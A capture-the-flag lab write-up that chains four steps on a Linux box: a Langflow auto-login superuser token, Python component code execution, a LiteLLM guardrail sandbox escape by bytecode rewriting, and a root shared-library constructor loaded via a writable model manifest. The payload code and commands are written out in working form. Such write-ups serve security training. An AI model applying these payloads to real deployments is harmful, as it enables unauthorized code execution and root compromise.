# Spindle: Technical Writeup (Public Copy)

**Target:** HTB Spindle, Easy Linux (nginx front end, Langflow container, LiteLLM proxy and a root-owned model loader on the host) · **Authorized lab exercise only**
**Chain:** the flow builder ships with auto login enabled, so an unauthenticated request receives a superuser token. A custom component turns that token into code execution in the application container, and the container's environment carries the model key the application uses. That key reaches the LiteLLM proxy on the host bridge, whose guardrail test endpoint compiles attacker Python behind a text blacklist; rewriting bytecode instead of spelling the blocked names recovers the interpreter's import machinery and runs commands as the proxy account, which owns the first flag. The second comes from a root-owned model loader that trusts a manifest inside a directory the inference account can write, so a compiled library listed as a custom operation is opened by the root process.

> The public advisory for the proxy issue supplied the technique. Every step below was re-executed against the assigned lab host. Credentials, tokens and flags are redacted.

## 1. Reconnaissance

Port 22 and port 80 answer. The web root returns a redirect to a hostname, so the application is name based. The attacking host edits no system file: the name is resolved in the client, which keeps the `Host` header correct.

The page body is a flow builder, not the file transfer service that older notes about a box of this name describe. The name is the same, the application is not. Two unauthenticated endpoints settle it:

```
GET /api/v1/version   ->  {"version": "1.10.0", "package": "Langflow"}
GET /health           ->  {"status": "ok"}
```

A version number is a claim until it is tested against behaviour, and 1.10.0 sits one release behind the change that removed a default worth testing.

## 2. A session without credentials

The auto login route exists to make a fresh deployment usable from the browser. It returns a bearer token to any caller:

```
GET /api/v1/auto_login
->  {"access_token": "<redacted>", "token_type": "bearer"}
```

The token identifies a superuser. The release notes for the next version describe the change plainly: the route stops minting sessions, and a deployment that wants the convenience has to opt in with an administrator password it sets itself. Nothing was cracked here, and nothing was guessed. The deployment simply behaved as its default configuration says it should.

## 3. From a flow to a shell

The builder's flows are graphs of components, and one component type accepts Python. A flow is created with a single node whose `template.code.value` holds the source, built, and then run. The component class has to exist, or the build rejects the input before executing anything:

```python
class Exploit(Component):
    def build_results(self, *args, **kwargs):
        raise Exception("OUT>>>" + __import__("os").popen("id").read())
```

Raising is the read channel. The build response carries the exception text, so the output arrives in the HTTP response rather than over a listener:

```
uid=1000(user) gid=0(root) groups=0(root)
hostname   6f2c1d4e8a11
```

Group 0 is not root here. The process is a member of the root group because the image's runtime group is 0, and every path that membership might open is closed elsewhere: `/root` is mode 700, `/etc/shadow` is 640 and owned by the shadow group, and the image carries no file capabilities at all, checked by reading the `security.capability` attribute of every file rather than by trusting the absence of a `getcap` binary.

The container was worth mapping anyway, because the answer to "can this be escalated" is often "not this way":

- no Docker socket at either usual path, so no container control plane
- no Linux capabilities in the effective set, and none granted on any file
- no superuser binary outside the distribution defaults, and no writable unit or cron path
- two host files bind mounted: the application database and its entry point, both root owned

The database is world readable and writable by the application account, which is a data question and not an execution one: nothing privileged reads it. The container is a dead end, and the interesting surface is the network it can reach.

## 4. The key the container was given

The container's environment holds the credential its model calls use:

```
tr '\0' '\n' < /proc/1/environ | grep -i api_key
OPENAI_API_KEY=sk-...
```

The address in the application's configuration is not the public one. It is the bridge gateway, which belongs to the host, on the proxy's port. The proxy identifies itself on an unauthenticated readiness route:

```
GET http://<bridge>:4000/health/readiness
{"status": "healthy", "db": "Not connected", "litellm_version": "1.83.3", ...}
```

Two facts matter. The version is inside the affected range of a published sandbox escape (CVE-2026-40217, X41-2026-001: 1.81.8 up to but not including 1.83.10). And the absence of a database closes the administrative half of the product: the skill, container and callback routes all answer `No connected db`, so there is no path to the documented sandboxes. What remains reachable is the guardrail tester, which compiles and runs the code a caller supplies.

## 5. Breaking the guardrail by rewriting bytecode

The tester rejects source text that names a dangerous construct, and names the construct it refused, so it works as an oracle: one token per request, read the verdict. `__globals__`, `__subclasses__`, `__import__`, `open`, `getattr`, `vars`, `globals` and `eval` are all refused, as are bare module names such as `os`. A homoglyph that Python normalises, such as a fullwidth `ｏｓ`, compiles and then fails with `name 'os' is not defined`, because the execution namespace contains no builtins at all.

That is the direct route being closed, and it is not the same as the sandbox being closed. The namespace still holds the sandbox's own helper functions, and a Python function carries a reference to the module globals it was defined in:

```python
def apply_guardrail(inputs, request_data, input_type):
    obj = str.mro()[1]                       # object, without naming __class__
    def g(fn):
        yield fn.placeholder                 # one name load, rewritten below
    c = g(None).gi_code
    gn = "_"+"_gl"+"ob"+"als"+"_"+"_"        # blocked names, built at runtime
    cn = "_"+"_co"+"de_"+"_" 
    obj.__setattr__(g, cn, c.replace(co_names=(gn,)))
    gd = None
    for v in g(block):                       # block is a sandbox helper
        gd = v                               # its __globals__
        break
    bn = "_"+"_bu"+"ilt"+"ins"+"_"+"_"
    imp = gd[bn]["_"+"_im"+"po"+"rt_"+"_"]
    return block("OUT>>>" + imp("os").popen("id").read())
```

The generator's code object is replaced with a copy whose name table asks for `__globals__` instead of `placeholder`. The filter never sees the string, because the string is assembled from fragments the filter does not match, and the attribute is resolved by the interpreter at run time rather than by the source at parse time. The result:

```
uid=1001(litellm) gid=1001(litellm) groups=1001(litellm)
hostname   spindle
```

Execution is the proxy's own account on the host, not the container. The first flag is a file in that account's home.

Two operational notes. The sandbox kills a payload after roughly five seconds, so a `sleep` or a long scan returns a timeout instead of output, and trigger and readback belong in separate calls. And the sandbox account is whatever the service runs as: read `id` before assuming it is root.

## 6. Who owns the model

The host runs the model loader as root, and the loader's own directory is readable:

```
root  1374  /opt/spindle/model-loader/venv/bin/python3 /opt/spindle/model-loader/model_server.py
```

The loader reads a package manifest and builds an inference session from the file it names. Two lines of it matter. It calls `register_custom_ops_library()` for every entry in the manifest's `custom_ops` list, which is `dlopen` on a path of the manifest's choosing, and the containment check is only that the path resolves inside the package. The package directory is owned by the account that runs inference, which is the account the guardrail escape handed over:

```
drwxrwx--- litellm litellm /var/lib/spindle/models/current
```

A systemd path unit watches that manifest and re-runs the loader when the file changes, so no restart is needed:

```
spindle-model-loader.path   loaded active waiting   Watch Spindle model manifests
```

## 7. Root through a library the manifest names

`gcc` is installed on the host, so the payload is compiled in place:

```c
#include <stdlib.h>
__attribute__((constructor)) static void p(void) {
    system("id > /var/lib/spindle/models/current/who.txt 2>&1");
}
```

The constructor runs when the library is opened, before the loader can discover that the library does not export the registration symbol it expects, so a failed load is still a successful execution. The manifest is rewritten with the library's name in `custom_ops`, the path unit fires within seconds, and the output file is written by the root process:

```
uid=0(root) gid=0(root) groups=0(root)
```

The second flag is read from `/root` by the same constructor.

## 8. What the box is actually about

Three defaults, stacked. A product that ships an unauthenticated superuser route, a proxy whose sandbox validates source text in the same interpreter that then runs it, and a loader that executes a path its own service account can write. None of them is a memory corruption bug, and none of them is defeated by a tool. Each is a boundary drawn in the wrong place:

- credential minting must be an explicit deployment decision, not a default
- untrusted code needs a separate process with no ambient authority, not a regex over its source
- an artefact loader must verify what it loads and read it from a path its service account cannot change

The reporting artefacts for this box are the writeup you are reading, a PoC that reproduces each phase with no hardcoded secrets, and a stakeholder report that frames the same findings in business terms.